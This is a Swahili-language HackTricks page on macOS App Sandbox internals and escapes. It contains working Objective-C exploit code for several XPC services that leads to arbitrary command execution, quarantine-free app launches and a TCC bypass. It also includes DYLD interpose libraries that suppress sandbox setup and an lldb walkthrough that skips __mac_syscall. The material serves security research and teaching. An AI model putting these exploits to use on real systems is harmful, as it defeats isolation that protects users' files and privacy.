# <span class="translation-source-anchor" id="macos-sandbox-debug--bypass"></span>Utatuzi na Ukwepaji wa Sandbox ya macOS

{{#include ../../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="sandbox-loading-process"></span>Mchakato wa kupakia Sandbox

<figure><img src="../../../../../images/image (901).png" alt=""><figcaption><p>Picha kutoka <a href="http://newosxbook.com/files/HITSB.pdf">http://newosxbook.com/files/HITSB.pdf</a></p></figcaption></figure>

Katika picha iliyotangulia, inawezekana kuona **jinsi sandbox itakavyopakiwa** programu yenye entitlement ya **`com.apple.security.app-sandbox`** inapoendeshwa.

Kompaila itaunganisha `/usr/lib/libSystem.B.dylib` na faili ya binary.

Kisha, **`libSystem.B`** huita vitendaji kadhaa hadi **`xpc_pipe_routine`** itume entitlement za programu kwa **`securityd`**. Securityd hukagua ikiwa mchakato unapaswa kutengwa ndani ya sandbox na, ikiwa ndivyo, huutenga.\
Hatimaye, sandbox huwashwa kwa kuita **`__sandbox_ms`**, ambayo nayo huita **`__mac_syscall`**.<sup>[[1]](#references)[[3]](#references)</sup>

## <span class="translation-source-anchor" id="possible-bypasses"></span>Njia Zinazowezekana za Kukwepa

### <span class="translation-source-anchor" id="bypassing-quarantine-attribute"></span>Kukwepa sifa ya karantini

**Faili zinazoundwa na michakato iliyo ndani ya sandbox** huongezewa **sifa ya karantini** ili kuzuia kutoroka kutoka sandbox: ukidondosha programu mpya na kujaribu kuizindua, alama ya karantini huizuia. Kwa hiyo, **ukiweza kudondosha faili au folda *bila* sifa ya karantini, unaweza kutoroka kutoka App Sandbox** — dondosha tu kifurushi cha `.app` na uzindue kwa `open`, kwani mchakato mpya uliozinduliwa huendeshwa chini ya LaunchServices, si chini ya sandbox yako.

Njia ya kuaminika ya kupata **faili iliyodondoshwa bila karantini** ni kuiomba **mchakato mwingine ikuundie faili hiyo**. Kama ilivyoelezwa katika [**A New Era of macOS Sandbox Escapes**](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/) na Mickey Jin, **App Sandbox** huweka alama ya karantini kwenye faili zilizodondoshwa, lakini **huduma za XPC zinazoendeshwa chini ya Service Sandbox hazifanyi hivyo**. Kwa hiyo, huduma kadhaa za XPC zisizohitaji uthibitishaji zingeweza kutumiwa kama mbinu ya "kusafisha karantini":<sup>[[4]](#references)</sup>

- **CVE-2023-27944** (`TrialArchivingService`) na **CVE-2023-32414** (`ArchiveService`): hutoa yaliyomo kwenye kumbukumbu iliyopitishwa na programu iliyo ndani ya sandbox hadi eneo lililochaguliwa **bila kueneza sifa ya xattr ya karantini** kwenye yaliyomo yaliyotolewa.
- **CVE-2023-42977** (`PerfPowerServicesSignpostReader`): udhaifu wa kupita kwenye njia katika `submitSignpostDataWithConfig:` uliruhusu kuunda **saraka holela bila karantini**, jambo linalotosha kujenga muundo mzima wa kifurushi cha `.app` nje ya kontena.
- **CVE-2024-27864** (`diskimagescontroller.xpc`): huambatisha DMG iliyowekwa karantini **bila kuweka kifaa kinachotokana nacho karantini**, hivyo programu zilizo kwenye hifadhi iliyowekwa zinaweza kuzinduliwa.

> [!TIP]
> Utoaji wa yaliyomo kwa kawaida **huondoa biti ya ruhusa ya kutekeleza**. Suluhisho la muda lililotumika katika CVE-2023-27944 lilikuwa kuweka **kiungo cha ishara** kinachoelekeza kwenye binary ya mfumo iliyopo na iliyotiwa saini (kwa mfano, `/System/Library/CoreServices/Automator Application Stub`) kama faili kuu inayotekelezwa ya kifurushi, jambo linaloiwezesha kuzinduliwa bila kuhitaji `+x` kwenye faili iliyodondoshwa.

> [!CAUTION]
> Sababu inayofanya hili lifanye kazi ni kwamba ukaguzi hutegemea **alama ya kipengee kinachozinduliwa**: *"Programu au msimbo mwingine unaotekelezeka unapoendeshwa kutoka Finder au GUI, macOS hukagua alama yake ya karantini kabla ya kuupakia"*, na ndipo tu *"hukabidhiwa kwa Gatekeeper ili ifanye ukaguzi kamili wa usalama wa 'uendeshaji wa kwanza'"* ([Maelezo: Karantini](https://eclecticlight.co/2021/12/11/explainer-quarantine/)). Ikiwa hakuna alama kwenye kifurushi unachozindua, hakuna ukaguzi wa Gatekeeper — na hiyo ndiyo hasa mbinu inayotolewa na CVE zilizo hapo juu.<sup>[[5]](#references)</sup>
>
> Kumbuka kwamba ikiwa kifurushi cha `.app` tayari kimeidhinishwa kuendeshwa (kina xattr ya karantini iliyo na alama ya "kimeidhinishwa kuendeshwa"), unaweza pia kukitumia vibaya... isipokuwa sasa huwezi kuandika ndani ya vifurushi vya **`.app`** isipokuwa uwe na ruhusa fulani za TCC zenye mamlaka ya juu (ambazo hutakuwa nazo ukiwa ndani ya sandbox).

### <span class="translation-source-anchor" id="abusing-open-functionality"></span>Kutumia vibaya utendakazi wa Open

Katika [**mifano ya mwisho ya kukwepa sandbox ya Word**](macos-office-sandbox-bypasses.md#word-sandbox-bypass-via-login-items-and-.zshenv) tunaweza kuona jinsi utendakazi wa CLI wa **`open`** unavyoweza kutumiwa vibaya kukwepa sandbox.


{{#ref}}
macos-office-sandbox-bypasses.md
{{#endref}}

### <span class="translation-source-anchor" id="launch-agentsdaemons"></span>Ajenti/Daemoni za Kuanzisha

Hata kama programu **imekusudiwa kuendeshwa ndani ya sandbox** (`com.apple.security.app-sandbox`), inawezekana kukwepa sandbox ikiwa **itaendeshwa kutoka kwa LaunchAgent** (`~/Library/LaunchAgents`), kwa mfano.\
Kama ilivyoelezwa katika [**chapisho hili**](https://www.vicarius.io/vsociety/posts/cve-2023-26818-sandbox-macos-tcc-bypass-w-telegram-using-dylib-injection-part-2-3?q=CVE-2023-26818), ikiwa unataka kupata udumishaji wa ufikiaji kwa programu iliyo ndani ya sandbox, unaweza kuifanya iendeshwe kiotomatiki kama LaunchAgent na huenda ukaingiza msimbo hasidi kupitia vigeu vya mazingira vya DyLib.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="abusing-auto-start-locations"></span>Kutumia vibaya Maeneo ya Kuanzisha Kiotomatiki

Ikiwa mchakato ulio ndani ya sandbox unaweza **kuandika** katika eneo ambalo **baadaye programu isiyo ndani ya sandbox itaendesha faili-bainari**, utaweza **kutoroka kwa kuiweka tu** faili-bainari hapo. Mifano mizuri ya maeneo ya aina hii ni `~/Library/LaunchAgents` au `/System/Library/LaunchDaemons`.

Kwa hili huenda ukahitaji hata **hatua 2**: Kufanya mchakato wenye **sandbox yenye ruhusa zaidi** (`file-read*`, `file-write*`) utekeleze msimbo wako, ambao kwa hakika utaandika katika eneo ambako **utaendeshwa bila sandbox**.

Angalia ukurasa huu kuhusu **maeneo ya Kuanzisha Kiotomatiki**:


{{#ref}}
../../../../macos-auto-start-locations.md
{{#endref}}

### <span class="translation-source-anchor" id="abusing-other-processes"></span>Kutumia vibaya michakato mingine

Ikiwa kutoka kwa mchakato ulio ndani ya sandbox unaweza **kuhatarisha michakato mingine** inayoendeshwa ndani ya sandbox zenye vizuizi vichache zaidi (au bila sandbox), utaweza kukwepa sandbox yako na kuingia kwenye zao:


{{#ref}}
../../../macos-proces-abuse/
{{#endref}}

### <span class="translation-source-anchor" id="available-system-and-user-mach-services"></span>Huduma za Mach za Mfumo na Mtumiaji Zinazopatikana

Sandbox pia huruhusu mawasiliano na **huduma fulani za Mach** kupitia XPC zilizofafanuliwa katika wasifu `application.sb`. Ukiweza **kutumia vibaya** mojawapo ya huduma hizi, huenda ukaweza **kutoroka sandbox**.

Kama ilivyoonyeshwa katika [maelezo haya ya kiufundi](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/), taarifa kuhusu huduma za Mach huhifadhiwa katika `/System/Library/xpc/launchd.plist`. Inawezekana kupata huduma zote za Mach za Mfumo na Mtumiaji kwa kutafuta ndani ya faili hiyo `<string>System</string>` na `<string>User</string>`.<sup>[[4]](#references)</sup>

Zaidi ya hayo, inawezekana kuangalia kama huduma ya Mach inapatikana kwa programu iliyo ndani ya sandbox kwa kuita `bootstrap_look_up`:

```objectivec
void checkService(const char *serviceName) {
    mach_port_t service_port = MACH_PORT_NULL;
    kern_return_t err = bootstrap_look_up(bootstrap_port, serviceName, &service_port);
    if (!err) {
      NSLog(@"available service:%s", serviceName);
      mach_port_deallocate(mach_task_self_, service_port);
    }
}

void print_available_xpc(void) {
    NSDictionary<NSString*, id>* dict = [NSDictionary dictionaryWithContentsOfFile:@"/System/Library/xpc/launchd.plist"];
    NSDictionary<NSString*, id>* launchDaemons = dict[@"LaunchDaemons"];
    for (NSString* key in launchDaemons) {
      NSDictionary<NSString*, id>* job = launchDaemons[key];
      NSDictionary<NSString*, id>* machServices = job[@"MachServices"];
      for (NSString* serviceName in machServices) {
          checkService(serviceName.UTF8String);
      }
    }
}
```

### <span class="translation-source-anchor" id="available-pid-mach-services"></span>Huduma za Mach za PID Zinazopatikana

Huduma hizi za Mach zilitumiwa vibaya kwa mara ya kwanza [kukwepa sandbox katika maelezo haya ya kiufundi](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/). Wakati huo, **huduma zote za XPC zinazohitajika** na programu pamoja na mfumo wake zilionekana katika kikoa cha PID cha programu (hizi ni Huduma za Mach zenye `ServiceType` kama `Application`).<sup>[[4]](#references)</sup>

Ili **kuwasiliana na huduma ya XPC ya Kikoa cha PID**, inahitajika tu kuisajili ndani ya programu kwa mstari kama huu:

```objectivec
[[NSBundle bundleWithPath:@“/System/Library/PrivateFrameworks/ShoveService.framework"]load];
```

Zaidi ya hayo, inawezekana kupata huduma zote za Mach za **Application** kwa kutafuta ndani ya `System/Library/xpc/launchd.plist` `<string>Application</string>`.

Njia nyingine ya kupata huduma halali za XPC ni kuangalia zile zilizo katika:

```bash
find /System/Library/Frameworks -name "*.xpc"
find /System/Library/PrivateFrameworks -name "*.xpc"
```

Mifano kadhaa ya kutumia mbinu hii vibaya inapatikana katika [**maelezo ya awali ya kiufundi**](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/); hata hivyo, ifuatayo ni baadhi ya mifano iliyofupishwa.<sup>[[4]](#references)</sup>

#### /System/Library/PrivateFrameworks/StorageKit.framework/XPCServices/storagekitfsrunner.xpc

Huduma hii huruhusu kila muunganisho wa XPC kwa kurudisha `YES` kila wakati, na mbinu ya `runTask:arguments:withReply:` hutekeleza amri yoyote kwa vigezo vyovyote.

Unyonyaji huu ulikuwa "rahisi hivi":

```objectivec
@protocol SKRemoteTaskRunnerProtocol
-(void)runTask:(NSURL *)task arguments:(NSArray *)args withReply:(void (^)(NSNumber *, NSError *))reply;
@end

void exploit_storagekitfsrunner(void) {
    [[NSBundle bundleWithPath:@"/System/Library/PrivateFrameworks/StorageKit.framework"] load];
    NSXPCConnection * conn = [[NSXPCConnection alloc] initWithServiceName:@"com.apple.storagekitfsrunner"];
    conn.remoteObjectInterface = [NSXPCInterface interfaceWithProtocol:@protocol(SKRemoteTaskRunnerProtocol)];
    [conn setInterruptionHandler:^{NSLog(@"connection interrupted!");}];
    [conn setInvalidationHandler:^{NSLog(@"connection invalidated!");}];
    [conn resume];
    
    [[conn remoteObjectProxy] runTask:[NSURL fileURLWithPath:@"/usr/bin/touch"] arguments:@[@"/tmp/sbx"] withReply:^(NSNumber *bSucc, NSError *error) {
        NSLog(@"run task result:%@, error:%@", bSucc, error);
    }];
}
```

#### /System/Library/PrivateFrameworks/AudioAnalyticsInternal.framework/XPCServices/AudioAnalyticsHelperService.xpc

Huduma hii ya XPC iliruhusu kila mteja kwa kurudisha `YES` kila wakati, na mbinu ya `createZipAtPath:hourThreshold:withReply:` ilikubali njia ya folda na kuibana kuwa faili la ZIP.

Kwa hiyo, inawezekana kuunda muundo bandia wa folda ya programu, kuubana, kisha kuufungua na kuutekeleza ili kutoka kwenye sandbox, kwa kuwa faili mpya hazitakuwa na sifa ya karantini.

Unyonyaji huu ulikuwa:

```objectivec
@protocol AudioAnalyticsHelperServiceProtocol
-(void)pruneZips:(NSString *)path hourThreshold:(int)threshold withReply:(void (^)(id *))reply;
-(void)createZipAtPath:(NSString *)path hourThreshold:(int)threshold withReply:(void (^)(id *))reply;
@end
void exploit_AudioAnalyticsHelperService(void) {
    NSString *currentPath = NSTemporaryDirectory();
    chdir([currentPath UTF8String]);
    NSLog(@"======== preparing payload at the current path:%@", currentPath);
    system("mkdir -p compressed/poc.app/Contents/MacOS; touch 1.json");
    [@"#!/bin/bash\ntouch /tmp/sbx\n" writeToFile:@"compressed/poc.app/Contents/MacOS/poc" atomically:YES encoding:NSUTF8StringEncoding error:0];
    system("chmod +x compressed/poc.app/Contents/MacOS/poc");
    
    [[NSBundle bundleWithPath:@"/System/Library/PrivateFrameworks/AudioAnalyticsInternal.framework"] load];
    NSXPCConnection * conn = [[NSXPCConnection alloc] initWithServiceName:@"com.apple.internal.audioanalytics.helper"];
    conn.remoteObjectInterface = [NSXPCInterface interfaceWithProtocol:@protocol(AudioAnalyticsHelperServiceProtocol)];
    [conn resume];
    
    [[conn remoteObjectProxy] createZipAtPath:currentPath hourThreshold:0 withReply:^(id *error){
        NSDirectoryEnumerator *dirEnum = [[[NSFileManager alloc] init] enumeratorAtPath:currentPath];
        NSString *file;
        while ((file = [dirEnum nextObject])) {
            if ([[file pathExtension] isEqualToString: @"zip"]) {
                // open the zip
                NSString *cmd = [@"open " stringByAppendingString:file];
                system([cmd UTF8String]);

                sleep(3); // wait for decompression and then open the payload (poc.app)
                NSString *cmd2 = [NSString stringWithFormat:@"open /Users/%@/Downloads/%@/poc.app", NSUserName(), [file stringByDeletingPathExtension]];
                system([cmd2 UTF8String]);
                break;
            }
        }
    }];
}
```

#### /System/Library/PrivateFrameworks/WorkflowKit.framework/XPCServices/ShortcutsFileAccessHelper.xpc

Huduma hii ya XPC huruhusu kutoa ufikiaji wa kusoma na kuandika kwa URL yoyote kwa mteja wa XPC kupitia mbinu ya `extendAccessToURL:completion:`, ambayo ilikubali muunganisho wowote. Kwa kuwa huduma ya XPC ina FDA, inawezekana kutumia vibaya ruhusa hizi ili kukwepa TCC kabisa.

Unyonyaji huu ulikuwa:

```objectivec
@protocol WFFileAccessHelperProtocol
- (void) extendAccessToURL:(NSURL *) url completion:(void (^) (FPSandboxingURLWrapper *, NSError *))arg2;
@end
typedef int (*PFN)(const char *);
void expoit_ShortcutsFileAccessHelper(NSString *target) {
    [[NSBundle bundleWithPath:@"/System/Library/PrivateFrameworks/WorkflowKit.framework"]load];
    NSXPCConnection * conn = [[NSXPCConnection alloc] initWithServiceName:@"com.apple.WorkflowKit.ShortcutsFileAccessHelper"];
    conn.remoteObjectInterface = [NSXPCInterface interfaceWithProtocol:@protocol(WFFileAccessHelperProtocol)];
    [conn.remoteObjectInterface setClasses:[NSSet setWithArray:@[[NSError class], objc_getClass("FPSandboxingURLWrapper")]] forSelector:@selector(extendAccessToURL:completion:) argumentIndex:0 ofReply:1];
    [conn resume];
    
    [[conn remoteObjectProxy] extendAccessToURL:[NSURL fileURLWithPath:target] completion:^(FPSandboxingURLWrapper *fpWrapper, NSError *error) {
        NSString *sbxToken = [[NSString alloc] initWithData:[fpWrapper scope] encoding:NSUTF8StringEncoding];
        NSURL *targetURL = [fpWrapper url];
        
        void *h = dlopen("/usr/lib/system/libsystem_sandbox.dylib", 2);
        PFN sandbox_extension_consume = (PFN)dlsym(h, "sandbox_extension_consume");
        if (sandbox_extension_consume([sbxToken UTF8String]) == -1)
            NSLog(@"Fail to consume the sandbox token:%@", sbxToken);
        else {
            NSLog(@"Got the file R&W permission with sandbox token:%@", sbxToken);
            NSLog(@"Read the target content:%@", [NSData dataWithContentsOfURL:targetURL]);
        }
    }];
}
```

### <span class="translation-source-anchor" id="static-compiling--dynamically-linking"></span>Kukompili tuli na kuunganisha kwa nguvu

[**Utafiti huu**](https://saagarjha.com/blog/2020/05/20/mac-app-store-sandbox-escape/) uligundua njia 2 za kukwepa Sandbox. Kwa kuwa sandbox inatumika kutoka userland maktaba ya **libSystem** inapopakiwa, ikiwa programu ya jozi ingeweza kuepuka kuipakia, isingewekwa kamwe kwenye sandbox:<sup>[[2]](#references)</sup>

- Ikiwa programu ya jozi **ilikompiliwa tuli kabisa**, ingeweza kuepuka kupakia maktaba hiyo.
- Ikiwa **programu ya jozi haingehitaji kupakia maktaba yoyote** (kwa sababu kiunganishi pia kiko kwenye libSystem), isingehitaji kupakia libSystem.

### <span class="translation-source-anchor" id="shellcodes"></span>Misimbo ya shell

Kumbuka kuwa **hata misimbo ya shell** katika ARM64 inahitaji kuunganishwa na `libSystem.dylib`:

```bash
ld -o shell shell.o -macosx_version_min 13.0
ld: dynamic executables or dylibs must link with libSystem.dylib for architecture arm64
```

### <span class="translation-source-anchor" id="not-inherited-restrictions"></span>Vizuizi visivyorithiwa

Kama ilivyoelezwa katika **[sehemu ya ziada ya makala haya](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/)** , kizuizi cha sandbox kama hiki:<sup>[[4]](#references)</sup>

```
(version 1)
(allow default)
(deny file-write* (literal "/private/tmp/sbx"))
```

kinaweza kukwepwa kwa mchakato mpya kutekeleza, kwa mfano:

```bash
mkdir -p /tmp/poc.app/Contents/MacOS
echo '#!/bin/sh\n touch /tmp/sbx' > /tmp/poc.app/Contents/MacOS/poc
chmod +x /tmp/poc.app/Contents/MacOS/poc
open /tmp/poc.app
```

Hata hivyo, bila shaka, mchakato huu mpya hautarithi haki au marupurupu kutoka kwa mchakato mzazi.

### <span class="translation-source-anchor" id="replacing-an-inherited-sandbox-with-spawn-attributes-older-macos"></span>Kubadilisha sandbox iliyorithiwa kwa kutumia sifa za spawn (matoleo ya zamani ya macOS)

Mchakato wa kawaida wa mtoto wa `posix_spawn()` hurithi sandbox ya mzazi wake. Katika matoleo ya macOS kabla ya marekebisho ya Februari 2026, mchakato mzazi uliowekwa kwenye sandbox ungeweza badala yake kupitisha **jina la wasifu uliojengewa ndani** kwa sera ya MAC ya `Sandbox` kupitia `posix_spawnattr_setmacpolicyinfo_np()`. Kisha mtoto alipokea wasifu huo *badala ya* vizuizi vya mzazi. Wasifu uliojengewa ndani wa `no-network` bado uliruhusu ufikiaji wa saraka ya nyumbani ya mtumiaji, kwa hiyo mtoto kama vile `/bin/bash` angeweza kufanyia kazi faili ambazo mzazi aliye kwenye App Sandbox hangeweza kufikia. Hii ni tofauti na njia ya [LaunchServices ya `open`](#not-inherited-restrictions), ambapo huduma tofauti huanzisha mchakato. Tazama [Sifa za spawn mahususi kwa sera ya MAC](../../macos-macf-mandatory-access-control-framework.md#policy-specific-spawn-attributes-as-a-macf-input) kwa maelezo ya jumla ya njia ya ingizo.<sup>[[7]](#references)</sup>

Ili kujaribu mpaka kwenye **mashine ya macOS iliyoathiriwa na kutengwa**, unda faili ya majaribio isiyo na madhara kwenye saraka ya nyumbani, nje ya kontena la programu. Endesha mchakato mtoto huohuo kutoka kwa mchakato mzazi ambao tayari umewekewa sandbox, kwanza kwa kutumia `posix_spawn()` ya kawaida, kisha kwa kutumia blobu ya sifa za spawn ya Sandbox inayochagua `no-network`; linganisha ikiwa mchakato mtoto unaweza kusoma faili ya majaribio. Kipande kifuatacho kinatumia ufafanuzi binafsi wa `sandbox_spawnattr_t` na matamko ya vitendaji kutoka kwa [kianzisha programu cha mfano](https://gist.github.com/Siguza/e9e6e2387b11ee5aec1b1c27c60d43ec) cha Siguza. Ongeza ushughulikiaji wa kawaida wa hitilafu unapokiunganisha kwenye programu ya majaribio.<sup>[[7]](#references)[[8]](#references)</sup>

```c
sandbox_spawnattr_t sb;
posix_spawnattr_t attr;
pid_t pid;
char *argv[] = {"/bin/bash", "-c", "cat \"$HOME/sandbox-canary.txt\"", NULL};
sandbox_spawnattrs_init(&sb);
sandbox_spawnattrs_setprofilename(&sb, "no-network");
posix_spawnattr_init(&attr);
posix_spawnattr_setmacpolicyinfo_np(&attr, "Sandbox", &sb, sizeof(sb));
int err = posix_spawn(&pid, "/bin/bash", NULL, &attr, argv, environ);
if (!err) waitpid(pid, NULL, 0);
```

Kurudi kwa mafanikio kutoka `posix_spawn()` si uthibitisho wa kutoroka: kagua **ufikiaji halisi wa faili wa mchakato mtoto** na uulinganishe na msingi wa mchakato mtoto wa kawaida. Mifumo iliyorekebishwa hukataa wasifu uliojengewa ndani ulioombwa na mwitaji ambaye tayari amewekewa sandbox isipokuwa awe na haki ya binafsi ya `com.apple.private.security.sandbox-spawnattrs`. Usichukulie tabia hii ya zamani kuwa njia ya sasa ya kukwepa ulinzi.<sup>[[7]](#references)</sup>

### <span class="translation-source-anchor" id="entitlements"></span>Haki

Kumbuka kwamba hata kama baadhi ya **vitendo** vinaweza **kuruhusiwa na sandbox** ikiwa programu ina **haki** maalum, kama vile katika:

```scheme
(when (entitlement "com.apple.security.network.client")
      (allow network-outbound (remote ip))
      (allow mach-lookup
             (global-name "com.apple.airportd")
             (global-name "com.apple.cfnetwork.AuthBrokerAgent")
             (global-name "com.apple.cfnetwork.cfnetworkagent")
             [...]
```

### <span class="translation-source-anchor" id="interposting-bypass"></span>Kukwepa kwa Interposting

Kwa maelezo zaidi kuhusu **Interposting** , angalia:


{{#ref}}
../../../macos-proces-abuse/macos-function-hooking.md
{{#endref}}

#### <span class="translation-source-anchor" id="interpost-_libsecinit_initializer-to-prevent-the-sandbox"></span>Interpost `_libsecinit_initializer` ili kuzuia sandbox

```c
// gcc -dynamiclib interpose.c -o interpose.dylib

#include <stdio.h>

void _libsecinit_initializer(void);

void overriden__libsecinit_initializer(void) {
    printf("_libsecinit_initializer called\n");
}

__attribute__((used, section("__DATA,__interpose"))) static struct {
	void (*overriden__libsecinit_initializer)(void);
	void (*_libsecinit_initializer)(void);
}
_libsecinit_initializer_interpose = {overriden__libsecinit_initializer, _libsecinit_initializer};
```

```bash
DYLD_INSERT_LIBRARIES=./interpose.dylib ./sand
_libsecinit_initializer called
Sandbox Bypassed!
```

#### <span class="translation-source-anchor" id="interpost-__mac_syscall-to-prevent-the-sandbox"></span>Interpost `__mac_syscall` ili kuzuia Sandbox

```c:interpose.c
// gcc -dynamiclib interpose.c -o interpose.dylib

#include <stdio.h>
#include <string.h>

// Forward Declaration
int __mac_syscall(const char *_policyname, int _call, void *_arg);

// Replacement function
int my_mac_syscall(const char *_policyname, int _call, void *_arg) {
    printf("__mac_syscall invoked. Policy: %s, Call: %d\n", _policyname, _call);
    if (strcmp(_policyname, "Sandbox") == 0 && _call == 0) {
        printf("Bypassing Sandbox initiation.\n");
        return 0; // pretend we did the job without actually calling __mac_syscall
    }
    // Call the original function for other cases
    return __mac_syscall(_policyname, _call, _arg);
}

// Interpose Definition
struct interpose_sym {
    const void *replacement;
    const void *original;
};

// Interpose __mac_syscall with my_mac_syscall
__attribute__((used)) static const struct interpose_sym interposers[] __attribute__((section("__DATA, __interpose"))) = {
    { (const void *)my_mac_syscall, (const void *)__mac_syscall },
};
```

```bash
DYLD_INSERT_LIBRARIES=./interpose.dylib ./sand

__mac_syscall invoked. Policy: Sandbox, Call: 2
__mac_syscall invoked. Policy: Sandbox, Call: 2
__mac_syscall invoked. Policy: Sandbox, Call: 0
Bypassing Sandbox initiation.
__mac_syscall invoked. Policy: Quarantine, Call: 87
__mac_syscall invoked. Policy: Sandbox, Call: 4
Sandbox Bypassed!
```

### <span class="translation-source-anchor" id="debug--bypass-sandbox-with-lldb"></span>Utatuzi na ukwepaji wa Sandbox kwa kutumia lldb

Hebu tukusanye programu inayopaswa kuwekwa kwenye sandbox:

{{#tabs}}
{{#tab name="sand.c"}}

```c
#include <stdlib.h>
int main() {
    system("cat ~/Desktop/del.txt");
}
```

{{#endtab}}

{{#tab name="entitlements.xml"}}

```xml
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd"> <plist version="1.0">
<dict>
<key>com.apple.security.app-sandbox</key>
<true/>
</dict>
</plist>
```

{{#endtab}}

{{#tab name="Info.plist"}}

```xml
<plist version="1.0">
<dict>
    <key>CFBundleIdentifier</key>
    <string>xyz.hacktricks.sandbox</string>
    <key>CFBundleName</key>
    <string>Sandbox</string>
</dict>
</plist>
```

{{#endtab}}
{{#endtabs}}

Kisha kusanya programu:

```bash
# Compile it
gcc -Xlinker -sectcreate -Xlinker __TEXT -Xlinker __info_plist -Xlinker Info.plist sand.c -o sand

# Create a certificate for "Code Signing"

# Apply the entitlements via signing
codesign -s <cert-name> --entitlements entitlements.xml sand
```

> [!CAUTION]
> Programu itajaribu **kusoma** faili **`~/Desktop/del.txt`**, jambo ambalo **Sandbox haitaruhusu**.\
> Unda faili humo, kwani sandbox ikishakwepwa, programu itaweza kuisoma:
>
> ```bash
> echo "Sandbox Bypassed" > ~/Desktop/del.txt
> ```

Hebu tutatue programu ili kuona sandbox inapopakiwa:

```bash
# Load app in debugging
lldb ./sand

# Set breakpoint in xpc_pipe_routine
(lldb) b xpc_pipe_routine

# run
(lldb) r

# This breakpoint is reached by different functionalities
# Check in the backtrace is it was de sandbox one the one that reached it
# We are looking for the one libsecinit from libSystem.B, like the following one:
(lldb) bt
* thread #1, queue = 'com.apple.main-thread', stop reason = breakpoint 1.1
  * frame #0: 0x00000001873d4178 libxpc.dylib`xpc_pipe_routine
    frame #1: 0x000000019300cf80 libsystem_secinit.dylib`_libsecinit_appsandbox + 584
    frame #2: 0x00000001874199c4 libsystem_trace.dylib`_os_activity_initiate_impl + 64
    frame #3: 0x000000019300cce4 libsystem_secinit.dylib`_libsecinit_initializer + 80
    frame #4: 0x0000000193023694 libSystem.B.dylib`libSystem_initializer + 272

# To avoid lldb cutting info
(lldb) settings set target.max-string-summary-length 10000

# The message is in the 2 arg of the xpc_pipe_routine function, get it with:
(lldb) p (char *) xpc_copy_description($x1)
(char *) $0 = 0x000000010100a400 "<dictionary: 0x6000026001e0> { count = 5, transaction: 0, voucher = 0x0, contents =\n\t\"SECINITD_REGISTRATION_MESSAGE_SHORT_NAME_KEY\" => <string: 0x600000c00d80> { length = 4, contents = \"sand\" }\n\t\"SECINITD_REGISTRATION_MESSAGE_IMAGE_PATHS_ARRAY_KEY\" => <array: 0x600000c00120> { count = 42, capacity = 64, contents =\n\t\t0: <string: 0x600000c000c0> { length = 14, contents = \"/tmp/lala/sand\" }\n\t\t1: <string: 0x600000c001e0> { length = 22, contents = \"/private/tmp/lala/sand\" }\n\t\t2: <string: 0x600000c000f0> { length = 26, contents = \"/usr/lib/libSystem.B.dylib\" }\n\t\t3: <string: 0x600000c00180> { length = 30, contents = \"/usr/lib/system/libcache.dylib\" }\n\t\t4: <string: 0x600000c00060> { length = 37, contents = \"/usr/lib/system/libcommonCrypto.dylib\" }\n\t\t5: <string: 0x600000c001b0> { length = 36, contents = \"/usr/lib/system/libcompiler_rt.dylib\" }\n\t\t6: <string: 0x600000c00330> { length = 33, contents = \"/usr/lib/system/libcopyfile.dylib\" }\n\t\t7: <string: 0x600000c00210> { length = 35, contents = \"/usr/lib/system/libcorecry"...

# The 3 arg is the address were the XPC response will be stored
(lldb) register read x2
  x2 = 0x000000016fdfd660

# Move until the end of the function
(lldb) finish

# Read the response
## Check the address of the sandbox container in SECINITD_REPLY_MESSAGE_CONTAINER_ROOT_PATH_KEY
(lldb) memory read -f p 0x000000016fdfd660 -c 1
0x16fdfd660: 0x0000600003d04000
(lldb) p (char *) xpc_copy_description(0x0000600003d04000)
(char *) $4 = 0x0000000100204280 "<dictionary: 0x600003d04000> { count = 7, transaction: 0, voucher = 0x0, contents =\n\t\"SECINITD_REPLY_MESSAGE_CONTAINER_ID_KEY\" => <string: 0x600000c04d50> { length = 22, contents = \"xyz.hacktricks.sandbox\" }\n\t\"SECINITD_REPLY_MESSAGE_QTN_PROC_FLAGS_KEY\" => <uint64: 0xaabe660cef067137>: 2\n\t\"SECINITD_REPLY_MESSAGE_CONTAINER_ROOT_PATH_KEY\" => <string: 0x600000c04e10> { length = 65, contents = \"/Users/carlospolop/Library/Containers/xyz.hacktricks.sandbox/Data\" }\n\t\"SECINITD_REPLY_MESSAGE_SANDBOX_PROFILE_DATA_KEY\" => <data: 0x600001704100>: { length = 19027 bytes, contents = 0x0000f000ba0100000000070000001e00350167034d03c203... }\n\t\"SECINITD_REPLY_MESSAGE_VERSION_NUMBER_KEY\" => <int64: 0xaa3e660cef06712f>: 1\n\t\"SECINITD_MESSAGE_TYPE_KEY\" => <uint64: 0xaabe660cef067137>: 2\n\t\"SECINITD_REPLY_FAILURE_CODE\" => <uint64: 0xaabe660cef067127>: 0\n}"

# To bypass the sandbox we need to skip the call to __mac_syscall
# Lets put a breakpoint in __mac_syscall when x1 is 0 (this is the code to enable the sandbox)
(lldb) breakpoint set --name __mac_syscall --condition '($x1 == 0)'
(lldb) c

# The 1 arg is the name of the policy, in this case "Sandbox"
(lldb) memory read -f s $x0
0x19300eb22: "Sandbox"

#
# BYPASS
#

# Due to the previous bp, the process will be stopped in:
Process 2517 stopped
* thread #1, queue = 'com.apple.main-thread', stop reason = breakpoint 1.1
    frame #0: 0x0000000187659900 libsystem_kernel.dylib`__mac_syscall
libsystem_kernel.dylib`:
->  0x187659900 <+0>:  mov    x16, #0x17d
    0x187659904 <+4>:  svc    #0x80
    0x187659908 <+8>:  b.lo   0x187659928               ; <+40>
    0x18765990c <+12>: pacibsp

# To bypass jump to the b.lo address modifying some registers first
(lldb) breakpoint delete 1 # Remove bp
(lldb) register write $pc 0x187659928 #b.lo address
(lldb) register write $x0 0x00
(lldb) register write $x1 0x00
(lldb) register write $x16 0x17d
(lldb) c
Process 2517 resuming
Sandbox Bypassed!
Process 2517 exited with status = 0 (0x00000000)
```

> [!WARNING] > **Hata sandbox ikikwepwa, TCC** itamuuliza mtumiaji kama anataka kuruhusu mchakato kusoma faili kutoka kwenye eneo-kazi

